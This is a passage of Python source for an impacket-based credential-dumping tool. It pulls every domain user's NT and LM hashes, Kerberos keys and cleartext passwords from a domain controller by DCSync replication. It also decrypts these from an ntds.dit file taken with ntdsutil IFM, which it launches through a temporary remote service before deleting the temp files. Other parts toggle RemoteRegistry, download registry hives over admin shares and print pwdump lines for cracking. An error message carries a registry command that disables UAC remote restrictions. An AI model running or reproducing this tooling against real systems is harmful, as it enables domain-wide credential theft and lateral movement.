            len(drsuapi.DRS_EXTENSIONS_INT()) - resp["ppextServer"]["cb"])
        answer.fromString(raw)
        if answer["dwReplEpoch"] != 0:
            drs["dwReplEpoch"] = answer["dwReplEpoch"]
            request["pextClient"]["cb"] = len(drs)
            request["pextClient"]["rgb"] = list(drs.getData())
            resp = dce.request(request)
            self._h_drs = resp["phDrs"]

        info = drsuapi.hDRSDomainControllerInfo(dce, self._h_drs, self.domain, 2)
        if info["pmsgOut"]["V2"]["cItems"] > 0:
            self._dsa_guid = info["pmsgOut"]["V2"]["rItems"][0]["NtdsDsaObjectGuid"]
        else:
            raise RuntimeError(
                "DRSDomainControllerInfo returned nothing for domain %r — is "
                "the target really a domain controller (and this a DC-capable "
                "account)?" % self.domain
            )
        self._dce = dce
        return dce

    def _connect_samr(self):
        dce = self.session.samr_dce
        server_handle = samr.hSamrConnect(dce)["ServerHandle"]
        resp = samr.hSamrLookupDomainInSamServer(dce, server_handle, self.domain)
        self.domain_sid = resp["DomainId"].formatCanonical()
        self._domain_handle = samr.hSamrOpenDomain(
            dce, serverHandle=server_handle, domainId=resp["DomainId"])["DomainHandle"]

    def _domain_users(self):
        dce = self.session.samr_dce
        enumeration_context = 0
        while True:
            more = False
            try:
                resp = samr.hSamrEnumerateUsersInDomain(
                    dce, self._domain_handle,
                    userAccountControl=samr.USER_NORMAL_ACCOUNT | samr.USER_WORKSTATION_TRUST_ACCOUNT |
                    samr.USER_SERVER_TRUST_ACCOUNT | samr.USER_INTERDOMAIN_TRUST_ACCOUNT,
                    enumerationContext=enumeration_context)
            except DCERPCException as e:
                if "STATUS_MORE_ENTRIES" not in str(e):
                    raise
                resp = e.get_packet()
                more = True
            for user in resp["Buffer"]["Buffer"]:
                yield user["Name"], user["RelativeId"]
            enumeration_context = resp["EnumerationContext"]
            if not more:
                return

    @staticmethod
    def _sid_to_bytes(sid_string):
        """'S-1-5-21-...-rid' -> packed binary SID (2.4.2.2 layout).
        Hand-rolled so we work on any impacket version (older releases
        don't export SID from impacket.dcerpc.v5.dtypes)."""
        parts = sid_string.split("-")
        revision = int(parts[1])
        authority = int(parts[2])
        subauthorities = [int(x) for x in parts[3:]]
        return (bytes([revision, len(subauthorities)]) +
                authority.to_bytes(6, "big") +
                b"".join(pack("<L", s) for s in subauthorities))

    def _sid_to_dsname(self, sid):
        packet_sid = self._sid_to_bytes(sid)
        ds_name = drsuapi.DSNAME()
        ds_name["SidLen"] = len(packet_sid)
        ds_name["Guid"] = 0
        ds_name["Sid"] = packet_sid
        ds_name["NameLen"] = 0
        ds_name["StringName"] = "\x00"
        ds_name["structLen"] = len(ds_name.getData())
        return ds_name

    def _guid_to_dsname(self, user_guid):
        ds_name = drsuapi.DSNAME()
        ds_name["SidLen"] = 0
        ds_name["Guid"] = string_to_bin(user_guid[1:-1])
        ds_name["Sid"] = ""
        ds_name["NameLen"] = 0
        ds_name["StringName"] = "\x00"
        ds_name["structLen"] = len(ds_name.getData())
        return ds_name

    def _get_record(self, ds_name):
        if self._partial_attr_set is None:
            self._prefix_table = []
            self._partial_attr_set = drsuapi.PARTIAL_ATTR_VECTOR_V1_EXT()
            self._partial_attr_set["dwVersion"] = 1
            self._partial_attr_set["cAttrs"] = len(self.ATTRTYP_TO_ATTID)
            for oid in self.ATTRTYP_TO_ATTID.values():
                self._partial_attr_set["rgPartialAttr"].append(
                    drsuapi.MakeAttid(self._prefix_table, oid))
        request = drsuapi.DRSGetNCChanges()
        request["hDrs"] = self._h_drs
        request["dwInVersion"] = 8
        request["pmsgIn"]["tag"] = 8
        request["pmsgIn"]["V8"]["uuidDsaObjDest"] = self._dsa_guid
        request["pmsgIn"]["V8"]["uuidInvocIdSrc"] = self._dsa_guid
        request["pmsgIn"]["V8"]["pNC"] = ds_name
        request["pmsgIn"]["V8"]["usnvecFrom"]["usnHighObjUpdate"] = 0
        request["pmsgIn"]["V8"]["usnvecFrom"]["usnHighPropUpdate"] = 0
        request["pmsgIn"]["V8"]["pUpToDateVecDest"] = NULL
        request["pmsgIn"]["V8"]["ulFlags"] = drsuapi.DRS_INIT_SYNC | drsuapi.DRS_WRIT_REP
        request["pmsgIn"]["V8"]["cMaxObjects"] = 1
        request["pmsgIn"]["V8"]["cMaxBytes"] = 0
        request["pmsgIn"]["V8"]["ulExtendedOp"] = drsuapi.EXOP_REPL_OBJ
        request["pmsgIn"]["V8"]["pPartialAttrSet"] = self._partial_attr_set
        request["pmsgIn"]["V8"]["PrefixTableDest"]["PrefixCount"] = len(self._prefix_table)
        request["pmsgIn"]["V8"]["PrefixTableDest"]["pPrefixEntry"] = self._prefix_table
        request["pmsgIn"]["V8"]["pPartialAttrSetEx1"] = NULL
        return self._dce.request(request)

    @staticmethod
    def _reply(record):
        return record["pmsgOut"]["V%d" % record["pdwOutVersion"]]

    def _attr_map(self, record):
        """-> {attrName: raw bytes or None} using the reply's prefix table."""
        prefix_table = self._reply(record)["PrefixTableSrc"]["pPrefixEntry"]
        out = {}
        for attr in self._reply(record)["pObjects"]["Entinf"]["AttrBlock"]["pAttr"]:
            try:
                att_id = drsuapi.OidFromAttid(prefix_table, attr["attrTyp"])
                table = self.ATTRTYP_TO_ATTID
            except Exception:
                att_id = attr["attrTyp"]
                table = self.NAME_TO_ATTRTYP
            for name, identifier in table.items():
                if identifier == att_id:
                    if attr["AttrVal"]["valCount"] > 0:
                        out[name] = b"".join(attr["AttrVal"]["pAVal"][0]["pVal"])
                    else:
                        out.setdefault(name, None)
                    break
        return out

    def _parse_supp_creds(self, blob):
        return parse_supp_creds(blob)

    def _decrypt_record(self, record):
        account = DomainAccount()
        attrs = self._attr_map(record)
        entinf = self._reply(record)["pObjects"]["Entinf"]
        account.rid = int.from_bytes(entinf["pName"]["Sid"][-4:], "little")

        if attrs.get("sAMAccountName"):
            account.name = attrs["sAMAccountName"].decode("utf-16le")
        if attrs.get("userPrincipalName"):
            account.domain = attrs["userPrincipalName"].decode("utf-16le").split("@")[-1]
        if attrs.get("userAccountControl"):
            uac = int.from_bytes(attrs["userAccountControl"][:4], "little")
            account.enabled = not bool(uac & 0x0002)
        if attrs.get("pwdLastSet"):
            account.pwd_last_set = nt_time_to_datetime(attrs["pwdLastSet"][:8])

        if attrs.get("dBCSPwd"):
            lm_blob = drsuapi.DecryptAttributeValue(self._dce, attrs["dBCSPwd"])
            account.lm_hash = drsuapi.removeDESLayer(lm_blob, account.rid)
        if attrs.get("unicodePwd"):
            nt_blob = drsuapi.DecryptAttributeValue(self._dce, attrs["unicodePwd"])
            account.nt_hash = drsuapi.removeDESLayer(nt_blob, account.rid)
        if attrs.get("supplementalCredentials"):
            supp = drsuapi.DecryptAttributeValue(self._dce, attrs["supplementalCredentials"])
            if len(supp) > 24:
                account.kerberos_keys, account.cleartext = self._parse_supp_creds(supp)
        return account

    def dump(self):
        if self.domain is None:
            self.domain = self.session.smb.getServerDomain() or ""
        if not self.domain:
            raise RuntimeError("could not determine the target's domain name; pass -d DOMAIN")
        info("Target domain: %s" % self.domain)

        self._connect_samr()
        info("Domain SID: %s — enumerating users over SAMR..." % self.domain_sid)
        self._connect_drs()
        info("DRSUAPI bound (DCSync) — replicating secrets via DRSGetNCChanges...")

        accounts = []
        for _name, rid in self._domain_users():
            sid = "%s-%d" % (self.domain_sid, rid)
            try:
                record = self._get_record(self._sid_to_dsname(sid))
            except drsuapi.DCERPCSessionError:
                cracked = drsuapi.hDRSCrackNames(
                    self._dce, self._h_drs, 0,
                    drsuapi.DS_NAME_FORMAT.DS_SID_OR_SID_HISTORY_NAME,
                    drsuapi.DS_NAME_FORMAT.DS_UNIQUE_ID_NAME, (sid,))
                items = cracked["pmsgOut"]["V1"]["pResult"]["rItems"]
                if not items or items[0]["status"] != 0:
                    continue
                record = self._get_record(self._guid_to_dsname(items[0]["pName"][:-1]))
            if self._reply(record)["cNumObjects"] == 0:
                continue
            try:
                accounts.append(self._decrypt_record(record))
            except Exception as e:
                warn("failed to decrypt RID %d (%s): %s" % (rid, _name, e))
        return accounts

    def finish(self):
        if self._dce is not None:
            try:
                self._dce.disconnect()
            except Exception:
                pass

class PEKLIST_ENC(Structure):
    structure = (
        ("Header", '8s=b""'),
        ("KeyMaterial", '16s=b""'),
        ("EncryptedPek", ":"),
    )

class PEKLIST_PLAIN(Structure):
    structure = (
        ("Header", '32s=b""'),
        ("DecryptedPek", ":"),
    )

class PEK_KEY(Structure):
    structure = (
        ("Header", '1s=b""'),
        ("Padding", '3s=b""'),
        ("Key", '16s=b""'),
    )

class CRYPTED_HASH(Structure):
    structure = (
        ("Header", '8s=b""'),
        ("KeyMaterial", '16s=b""'),
        ("EncryptedHash", '16s=b""'),
    )

class CRYPTED_HASHW16(Structure):
    structure = (
        ("Header", '8s=b""'),
        ("KeyMaterial", '16s=b""'),
        ("Unknown", "<L=0"),
        ("EncryptedHash", ":"),
    )

class CRYPTED_BLOB(Structure):
    structure = (
        ("Header", '8s=b""'),
        ("KeyMaterial", '16s=b""'),
        ("EncryptedHash", ":"),
    )

class NTDSFileDumper(object):
    NAME_TO_INTERNAL = {
        "name": b"ATTm3",
        "objectSid": b"ATTr589970",
        "userAccountControl": b"ATTj589832",
        "sAMAccountName": b"ATTm590045",
        "sAMAccountType": b"ATTj590126",
        "userPrincipalName": b"ATTm590480",
        "unicodePwd": b"ATTk589914",
        "dBCSPwd": b"ATTk589879",
        "ntPwdHistory": b"ATTk589918",
        "lmPwdHistory": b"ATTk589984",
        "pekList": b"ATTk590689",
        "supplementalCredentials": b"ATTk589949",
        "pwdLastSet": b"ATTq589920",
    }
    ACCOUNT_TYPES = (0x30000000, 0x30000001, 0x30000002)

    def __init__(self, records, bootkey, with_history=False):
        self._records = records
        self.bootkey = bootkey
        self.with_history = with_history
        self._pek = []
        self._tmp_users = []

    @classmethod
    def from_file(cls, ntds_path, bootkey, with_history=False):
        db = ESENT_DB(ntds_path)
        cursor = db.openTable("datatable")
        filter_tables = {col: 1 for col in cls.NAME_TO_INTERNAL.values()}

        def gen():
            while True:
                try:
                    row = db.getNextRow(cursor, filter_tables=filter_tables)
                except Exception:
                    continue
                if row is None:
                    return
                yield row

        return cls(gen(), bootkey, with_history)

    def _decrypt_pek_list(self, peklist):
        enc = PEKLIST_ENC(peklist)
        if enc["Header"][:4] == b"\x02\x00\x00\x00":
            hash_ctx = MD5.new(self.bootkey)
            for _ in range(1000):
                hash_ctx.update(enc["KeyMaterial"])
            tmp_key = hash_ctx.digest()
            plain = PEKLIST_PLAIN(ARC4.new(tmp_key).encrypt(enc["EncryptedPek"]))
            for i in range(len(plain["DecryptedPek"]) // 20):
                pek = PEK_KEY(plain["DecryptedPek"][i * 20 : (i + 1) * 20])
                self._pek.append(pek["Key"])
        elif enc["Header"][:4] == b"\x03\x00\x00\x00":
            plain = PEKLIST_PLAIN(decrypt_aes_cbc(self.bootkey, enc["EncryptedPek"], enc["KeyMaterial"]))
            pos, cur_index = 0, 0
            while True:
                entry = plain["DecryptedPek"][pos : pos + 20]
                if len(entry) < 20:
                    break
                index, pek = unpack("<L16s", entry)
                if index != cur_index:
                    break
                self._pek.append(pek)
                cur_index += 1
                pos += 20
        else:
            raise RuntimeError("unknown pekList header %s" % hexlify(enc["Header"][:4]))
        for i, pek in enumerate(self._pek):
            info("PEK #%d found & decrypted: 0x%s" % (i, hexlify(pek).decode()))

    def _get_pek(self):
        info("Searching for pekList in the datatable, be patient...")
        for record in self._records:
            if record.get(self.NAME_TO_INTERNAL["pekList"]) is not None:
                self._decrypt_pek_list(unhexlify(record[self.NAME_TO_INTERNAL["pekList"]]))
                break
            if self._is_user(record):
                self._tmp_users.append(record)
        if not self._pek:
            raise RuntimeError("pekList not found in ntds.dit")

    def _pek_from_header(self, header):
        pek_index = header[4]
        if pek_index >= len(self._pek):
            raise RuntimeError("secret references PEK #%d but only %d known" % (pek_index, len(self._pek)))
        return self._pek[pek_index]

    def _remove_rc4_layer(self, crypted):
        key = ARC4.new(md5(self._pek_from_header(crypted["Header"]) + crypted["KeyMaterial"]))
        return key.encrypt(crypted["EncryptedHash"])

    def _remove_des_layer(self, blob16, rid):
        k1, k2 = des_keys_from_rid(rid)
        return DES.new(k1, DES.MODE_ECB).decrypt(blob16[:8]) + DES.new(k2, DES.MODE_ECB).decrypt(blob16[8:16])

    def _decrypt_hash_blob(self, raw):
        enc = CRYPTED_HASH(raw)
        if enc["Header"][:4] == b"\x13\x00\x00\x00":
            w16 = CRYPTED_HASHW16(raw)
            tmp = decrypt_aes_cbc(self._pek_from_header(w16["Header"]),
                                  w16["EncryptedHash"][:16], w16["KeyMaterial"])
        else:
            tmp = self._remove_rc4_layer(enc)
        return tmp[:16]

    def _decrypt_supp_blob(self, raw):
        enc = CRYPTED_BLOB(raw)
        if enc["Header"][:4] == b"\x13\x00\x00\x00":
            return decrypt_aes_cbc(self._pek_from_header(enc["Header"]),
                                   enc["EncryptedHash"][4:], enc["KeyMaterial"])
        return self._remove_rc4_layer(enc)

    @staticmethod
    def _cell(record, name):
        value = record.get(NTDSFileDumper.NAME_TO_INTERNAL[name])
        if value is None:
            return None
        if name in ("sAMAccountType", "userAccountControl", "pwdLastSet"):
            return int(value, 16) if isinstance(value, str) else int(value)
        if name in ("unicodePwd", "dBCSPwd", "ntPwdHistory", "lmPwdHistory",
                    "pekList", "supplementalCredentials", "objectSid"):
            return unhexlify(value)
        return value

    def _is_user(self, record):
        account_type = self._cell(record, "sAMAccountType")
        return account_type is not None and account_type in self.ACCOUNT_TYPES

    def _decrypt_record(self, record):
        account = DomainAccount()
        sid = self._cell(record, "objectSid")
        if sid and len(sid) >= 8:
            account.rid = unpack(">L", sid[-4:])[0]
        account.name = record.get(self.NAME_TO_INTERNAL["sAMAccountName"]) or ""
        upn = record.get(self.NAME_TO_INTERNAL["userPrincipalName"])
        if upn:
            account.domain = upn.split("@")[-1]
        uac = self._cell(record, "userAccountControl")
        if uac is not None:
            account.enabled = not bool(uac & 0x0002)
        pwd_last = self._cell(record, "pwdLastSet")
        if pwd_last:
            account.pwd_last_set = nt_time_to_datetime(pack("<Q", pwd_last))

        lm_raw = self._cell(record, "dBCSPwd")
        if lm_raw:
            account.lm_hash = self._remove_des_layer(self._decrypt_hash_blob(lm_raw), account.rid)
        nt_raw = self._cell(record, "unicodePwd")
        if nt_raw:
            account.nt_hash = self._remove_des_layer(self._decrypt_hash_blob(nt_raw), account.rid)

        supp_raw = self._cell(record, "supplementalCredentials")
        if supp_raw and len(supp_raw) > 24:
            account.kerberos_keys, account.cleartext = parse_supp_creds(self._decrypt_supp_blob(supp_raw))

        if self.with_history:
            for col in ("ntPwdHistory", "lmPwdHistory"):
                hist_raw = self._cell(record, col)
                if not hist_raw:
                    continue
                enc = CRYPTED_BLOB(hist_raw)
                if enc["Header"][:4] == b"\x13\x00\x00\x00":
                    w16 = CRYPTED_HASHW16(hist_raw)
                    tmp = decrypt_aes_cbc(self._pek_from_header(w16["Header"]),
                                          w16["EncryptedHash"], w16["KeyMaterial"])
                else:
                    tmp = self._remove_rc4_layer(enc)
                entries = []
                for i in range(len(tmp) // 16):
                    entries.append(self._remove_des_layer(tmp[i * 16 : (i + 1) * 16], account.rid))
                account.history["nt" if col == "ntPwdHistory" else "lm"] = entries[1:]
        return account

    def dump(self):
        self._get_pek()
        accounts = []
        for record in list(self._tmp_users) + list(self._records):
            if not self._is_user(record):
                continue
            try:
                accounts.append(self._decrypt_record(record))
            except Exception as e:
                try:
                    name = record.get(self.NAME_TO_INTERNAL["sAMAccountName"], "?")
                except Exception:
                    name = "?"
                warn("failed to decrypt row for %s: %s" % (name, e))
        return accounts

class TargetSession(object):
    ADMIN_SHARES = (("ADMIN$", "Temp\\"), ("C$", "Windows\\Temp\\"))

    def __init__(self, target, port, username, password, domain, lm_hash, nt_hash,
                 use_kerberos=False, dc_ip=None, aes_key=""):
        self.target = target
        self.port = port
        self.username = username
        self.password = password
        self.domain = domain
        self.lm_hash = lm_hash
        self.nt_hash = nt_hash
        self.kerberos = use_kerberos
        self.dc_ip = dc_ip
        self.aes_key = aes_key

        self.smb = None
        self._scmr = None
        self._rrp = None
        self._samr = None
        self._sc_manager = None
        self._service_handle = None
        self._should_stop = False
        self._was_disabled = False

    def connect(self):
        self.smb = SMBConnection(self.target, self.target, sess_port=self.port, timeout=60)
        if self.kerberos:
            self.smb.kerberosLogin(
                self.username, self.password or "", self.domain,
                self.lm_hash, self.nt_hash, self.aes_key, self.dc_ip,
            )
        else:
            self.smb.login(self.username, self.password or "", self.domain, self.lm_hash, self.nt_hash)
        if self.smb.isGuestSession():
            warn("Server granted a GUEST session — credentials were likely rejected. "
                 "Hash dumping needs local-admin rights.")
        try:
            os_name = self.smb.getServerOS()
            server_name = self.smb.getServerName()
        except Exception:
            os_name, server_name = "unknown", ""
        info("Target: %s   OS: %s   Name: %s" % (self.target, os_name, server_name))
        info("Authenticated as: %s\\%s%s" % (
            self.domain or "(local)",
            self.username,
            "  (pass-the-hash)" if self.nt_hash and not self.password else "",
        ))

    def _dce_over_pipe(self, pipe_name, iface_uuid):
        rpc = transport.DCERPCTransportFactory(r"ncacn_np:445[\pipe\%s]" % pipe_name)
        rpc.set_smb_connection(self.smb)
        dce = rpc.get_dce_rpc()
        dce.connect()
        dce.bind(iface_uuid)
        return dce

    @property
    def scmr_dce(self):
        if self._scmr is None:
            self._scmr = self._dce_over_pipe("svcctl", scmr.MSRPC_UUID_SCMR)
        return self._scmr

    @property
    def rrp_dce(self):
        if self._rrp is None:
            self._rrp = self._dce_over_pipe("winreg", rrp.MSRPC_UUID_RRP)
        return self._rrp

    @property
    def samr_dce(self):
        if self._samr is None:
            self._samr = self._dce_over_pipe("samr", samr.MSRPC_UUID_SAMR)
        return self._samr

    def looks_like_dc(self):
        """True if the NTDS directory service is installed (DC-only).

        Returns True / False definitively via the Service Control Manager —
        the actual NTDS service exists only on promoted DCs (the registry
        key Services\\NTDS also shows up on some workstations). Returns None
        when the probe itself failed and the answer is unknown.
        """
        try:
            dce = self.scmr_dce
            manager = scmr.hROpenSCManagerW(dce)["lpScHandle"]
        except Exception:
            return None
        try:
            resp = scmr.hROpenServiceW(dce, manager, "NTDS")
            scmr.hRCloseServiceHandle(dce, resp["lpServiceHandle"])
            return True
        except scmr.DCERPCSessionError as e:
            if e.get_error_code() == system_errors.ERROR_SERVICE_DOES_NOT_EXIST:
                return False
            return None
        finally:
            try:
                scmr.hRCloseServiceHandle(dce, manager)
            except scmr.DCERPCSessionError:
                pass

    def _winreg_reachable(self):
        try:
            root = rrp.hOpenLocalMachine(self.rrp_dce)["phKey"]
            rrp.hBaseRegCloseKey(self.rrp_dce, root)
            return True
        except Exception:
            self._rrp = None
            return False

    def ensure_remote_registry(self):
        if self._winreg_reachable():
            info("RemoteRegistry service is already running.")
            return
        try:
            dce = self.scmr_dce
        except DCERPCException as e:
            raise RuntimeError(
                "Windows denied the RPC bind on \\pipe\\svcctl (%s).\n"
                "The SMB logon succeeded, but this session has no local-admin rights on the\n"
                "target. Most likely one of:\n"
                "  1) '%s' is NOT a member of the target's Administrators group\n"
                "     -> add it there (net localgroup administrators %s /add) or use an\n"
                "        admin account;\n"
                "  2) '%s' IS admin, but Windows UAC remote restrictions strip admin\n"
                "     rights from network logons of local accounts (everything except the\n"
                "     built-in Administrator). Fix on the target (lab only):\n"
                "       reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f\n"
                "     then retry, or use the built-in Administrator account.\n"
                "You can confirm the cause by running impacket-secretsdump with the same\n"
                "credentials — it will fail the same way." % (e, self.username, self.username, self.username)
            )
        try:
            self._sc_manager = scmr.hROpenSCManagerW(dce)["lpScHandle"]
        except scmr.DCERPCSessionError as e:
            raise RuntimeError(
                "Cannot open the remote Service Control Manager (%s) — your "
                "credentials are probably not local administrator on the target." % e
            )
        try:
            resp = scmr.hROpenServiceW(dce, self._sc_manager, "RemoteRegistry")
            self._service_handle = resp["lpServiceHandle"]
        except scmr.DCERPCSessionError as e:
            raise RuntimeError("RemoteRegistry service does not exist on the target (%s)." % e)

        status = scmr.hRQueryServiceStatus(dce, self._service_handle)["lpServiceStatus"]["dwCurrentState"]
        if status == scmr.SERVICE_RUNNING:
            info("RemoteRegistry service is already running.")
        elif status == scmr.SERVICE_STOPPED:
            config = scmr.hRQueryServiceConfigW(dce, self._service_handle)["lpServiceConfig"]
            if config["dwStartType"] == 0x4:
                info("RemoteRegistry is disabled — temporarily enabling it.")
                self._was_disabled = True
                scmr.hRChangeServiceConfigW(dce, self._service_handle, dwStartType=0x3)
            info("Starting RemoteRegistry service...")
            self._should_stop = True
            try:
                scmr.hRStartServiceW(dce, self._service_handle)
            except scmr.DCERPCSessionError as e:
                if e.get_error_code() != 0x420:
                    raise
        else:
            warn("RemoteRegistry is in an unexpected state (0x%x) — trying anyway." % status)

        for _ in range(10):
            time.sleep(1)
            if self._winreg_reachable():
                good("RemoteRegistry is up.")
                return
        raise RuntimeError("RemoteRegistry did not become reachable in time.")

    def restore(self):
        try:
            if self._service_handle is not None:
                dce = self._scmr or self.scmr_dce
                if self._should_stop:
                    info("Stopping RemoteRegistry service (restoring original state).")
                    try:
                        scmr.hRControlService(dce, self._service_handle, scmr.SERVICE_CONTROL_STOP)
                    except scmr.DCERPCSessionError:
                        pass
                if self._was_disabled:
                    info("Re-disabling RemoteRegistry service.")
                    try:
                        scmr.hRChangeServiceConfigW(dce, self._service_handle, dwStartType=0x4)
                    except scmr.DCERPCSessionError:
                        pass
                try:
                    scmr.hRCloseServiceHandle(dce, self._service_handle)
                except scmr.DCERPCSessionError:
                    pass
        except Exception as e:
            LOG.debug("service restore failed: %s", e)
        for dce in (self._rrp, self._scmr, self._samr):
            if dce is not None:
                try:
                    dce.disconnect()
                except Exception:
                    pass
        if self.smb is not None:
            try:
                self.smb.close()
            except Exception:
                pass

    def save_and_download_hive(self, hive_name, local_path):
        """Saves a hive server-side (done by RemoteRegistry as SYSTEM),
        downloads it over SMB and deletes the remote temp file."""
        dce = self.rrp_dce
        root = rrp.hOpenLocalMachine(dce)["phKey"]
        key_handle = None
        try:
            try:
                key_handle = rrp.hBaseRegCreateKey(dce, root, hive_name)["phkResult"]
            except rrp.DCERPCSessionError:
                key_handle = rrp.hBaseRegOpenKey(dce, root, hive_name)["phkResult"]
            tmp_name = "".join(random.choice(string.ascii_lowercase) for _ in range(8)) + ".tmp"
            rrp.hBaseRegSaveKey(dce, key_handle, "..\\Temp\\" + tmp_name)
        finally:
            if key_handle is not None:
                rrp.hBaseRegCloseKey(dce, key_handle)
            rrp.hBaseRegCloseKey(dce, root)

        data = self._download_with_fallback("Temp\\" + tmp_name)
        self._delete_with_fallback("Temp\\" + tmp_name)
        with open(local_path, "wb") as f:
            f.write(data)
        return local_path

    def run_command_via_service(self, command):
        """One-shot command execution through a throwaway service (smbexec
        style). This is the ONLY place remotehive executes code on a target;
        it exists so the locked ntds.dit can be dumped with ntdsutil."""
        dce = self.scmr_dce
        manager = scmr.hROpenSCManagerW(dce)["lpScHandle"]
        name = "".join(random.choice(string.ascii_lowercase) for _ in range(8))
        try:
            resp = scmr.hRCreateServiceW(dce, manager, name, name, lpBinaryPathName=command)
            service = resp["lpServiceHandle"]
            try:
                scmr.hRStartServiceW(dce, service)
            except scmr.DCERPCSessionError:
                pass
            scmr.hRDeleteService(dce, service)
            scmr.hRCloseServiceHandle(dce, service)
        finally:
            try:
                scmr.hRCloseServiceHandle(dce, manager)
            except scmr.DCERPCSessionError:
                pass

    def _file_exists(self, share, remote_path):
        try:
            tid = self.smb.connectTree(share)
            try:
                fid = self.smb.openFile(tid, remote_path, desiredAccess=0x0001, shareMode=0x7)
                self.smb.closeFile(tid, fid)
            finally:
                self.smb.disconnectTree(tid)
            return True
        except Exception:
            return False

    def _rmtree(self, share, remote_path):
        try:
            entries = self.smb.listPath(share, remote_path.replace("\\", "/") + "/*")
        except Exception:
            return
        for entry in entries:
            if entry.get_longname() in (".", ".."):
                continue
            child = remote_path + "\\" + entry.get_longname()
            if entry.is_directory() > 0:
                self._rmtree(share, child)
            else:
                try:
                    self.smb.deleteFile(share, child)
                except Exception:
                    pass
        try:
            self.smb.deleteDirectory(share, remote_path)
        except Exception:
            pass

    def acquire_ntds_ifm(self, local_dir):
        """Dumps ntds.dit + SYSTEM/SECURITY off the DC with ntdsutil IFM,
        downloads them into local_dir and scrubs the remote temp tree."""
        tag = "rh" + "".join(random.choice(string.ascii_lowercase) for _ in range(6))
        command = ('%COMSPEC% /Q /c ntdsutil "ac i ntds" "ifm" '
                   '"create full %SYSTEMROOT%\\Temp\\' + tag + '" q q')
        info("Executing ntdsutil IFM on the target via a temporary service...")
        self.run_command_via_service(command)

        ntds_rel = "Temp\\%s\\Active Directory\\ntds.dit" % tag
        system_rel = "Temp\\%s\\registry\\SYSTEM" % tag
        security_rel = "Temp\\%s\\registry\\SECURITY" % tag
        info("Waiting for the IFM dump to finish (can take a minute on large DBs)...")
        for _ in range(90):
            time.sleep(2)
            if self._file_exists("ADMIN$", ntds_rel) and self._file_exists("ADMIN$", system_rel):
                break
        else:
            raise RuntimeError("ntdsutil IFM did not produce the expected files in time")

        paths = {}
        ntds_local = os.path.join(local_dir, "%s_ntds.dit" % self.target.replace(":", "_"))
        system_local = os.path.join(local_dir, "%s_system.hive" % self.target.replace(":", "_"))
        with open(ntds_local, "wb") as f:
            f.write(self._download_with_fallback(ntds_rel))
        with open(system_local, "wb") as f:
            f.write(self._download_with_fallback(system_rel))
        paths["ntds"] = ntds_local
        paths["system"] = system_local
        good("ntds.dit downloaded -> %s" % ntds_local)
        good("SYSTEM hive downloaded -> %s" % system_local)
        try:
            security_local = os.path.join(local_dir, "%s_security.hive" % self.target.replace(":", "_"))
            with open(security_local, "wb") as f:
                f.write(self._download_with_fallback(security_rel))
            paths["security"] = security_local
            good("SECURITY hive downloaded -> %s" % security_local)
        except Exception as e:
            warn("SECURITY hive not downloaded: %s" % e)

        info("Removing the IFM temp directory on the target...")
        self._rmtree("ADMIN$", "Temp\\%s" % tag)
        return paths

    def _download_with_fallback(self, rel_to_windir):
        errors = []
        for share, prefix in self.ADMIN_SHARES:
            remote_path = prefix + rel_to_windir.split("Temp\\", 1)[1] if "Temp\\" in rel_to_windir else prefix + rel_to_windir
            tid = None
            tries = 0
            try:
                tid = self.smb.connectTree(share)
                while True:
                    try:
                        fid = self.smb.openFile(tid, remote_path, desiredAccess=0x0001, shareMode=0x7)
                        break
                    except SessionError as e:
                        if "STATUS_SHARING_VIOLATION" in str(e) and tries < 6:
                            time.sleep(2)
                            tries += 1
                            continue
                        raise
                try:
                    chunks = []
                    offset = 0
                    while True:
                        chunk = self.smb.readFile(tid, fid, offset, 65536)
                        if not chunk:
                            break
                        chunks.append(chunk)
                        offset += len(chunk)
                    return b"".join(chunks)
                finally:
                    self.smb.closeFile(tid, fid)
                    self.smb.deleteFile(share, remote_path)
            except Exception as e:
                errors.append("%s: %s" % (share, e))
        raise RuntimeError("could not download hive over ADMIN$/C$ (%s)" % "; ".join(errors))

    def _delete_with_fallback(self, rel_to_windir):
        for share, prefix in self.ADMIN_SHARES:
            try:
                self.smb.deleteFile(share, prefix + rel_to_windir.split("Temp\\", 1)[1])
                return
            except Exception:
                continue

def print_report(users, no_lm_hash=False):
    print()
    header = "%-24s %-6s %-10s %-34s %s" % ("User", "RID", "Status", "NT Hash", "Pwd Last Set")
    print(Color.dim(header))
    print(Color.dim("-" * len(header)))
    pwdump = []
    for user in sorted(users, key=lambda u: u.rid):
        status = "enabled" if user.enabled else "disabled"
        if user.locked:
            status += "/lock"
        if user.pwd_not_required:
            status += "/nopwd"
        if user.machine_account or (user.name.endswith("$") if user.name else False):
            status += "/machine"
        if not user.has_hashes:
            status += "/nohash"
        elif user.blank_password:
            status += "/BLANK!"
        print("%-24s %-6d %-10s %-34s %s" % (
            user.name[:24], user.rid, status,
            user.nt_hex if user.has_hashes else "-",
            user.pwd_last_set.strftime("%Y-%m-%d %H:%M") if user.pwd_last_set else "-",
        ))
        pwdump.append(user.pwdump_line())
        for nt_old in user.history.get("nt", []):
            print(Color.dim("        nt-history: %s" % hexlify(nt_old).decode()))
        for lm_old in user.history.get("lm", []):
            print(Color.dim("        lm-history: %s" % hexlify(lm_old).decode()))
    print()
    good("%d account(s). Pwdump lines (hashcat -m 1000 / john --format=NT):" % len(users))
    for line in pwdump:
        print("  " + line)
    if no_lm_hash:
        print(Color.dim("  (target policy NoLmHash=1: LM column is the empty-hash placeholder)"))
    return pwdump

def report_domain_accounts(accounts, args):
    info("Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)")
    pwdump, kerb_lines, clear_lines = [], [], []
    n_disabled = 0
    for account in sorted(accounts, key=lambda a: a.rid):
        if not account.enabled:
            n_disabled += 1
        pwdump.append(account.pwdump_line())
        for key_type, key_hex in account.kerberos_keys:
            kerb_lines.append("%s:%s:%s" % (account.full_name, key_type, key_hex))
        if account.cleartext:
            clear_lines.append("%s:CLEARTEXT:%s" % (account.full_name, account.cleartext))
    for line in pwdump:
        print("  " + line)
    good("%d domain account(s), %d disabled, %d Kerberos key(s), %d cleartext password(s)" % (
        len(accounts), n_disabled, len(kerb_lines), len(clear_lines)))
    for line in kerb_lines:
        print("  " + line)
    for line in clear_lines:
        print("  " + Color.yellow(line))
    if args.out:
        with open(args.out, "w") as f:
            f.write("\n".join(pwdump) + "\n")
        if kerb_lines:
            with open(args.out + ".kerberos", "w") as f:
                f.write("\n".join(kerb_lines) + "\n")
        if clear_lines:
            with open(args.out + ".cleartext", "w") as f:
                f.write("\n".join(clear_lines) + "\n")
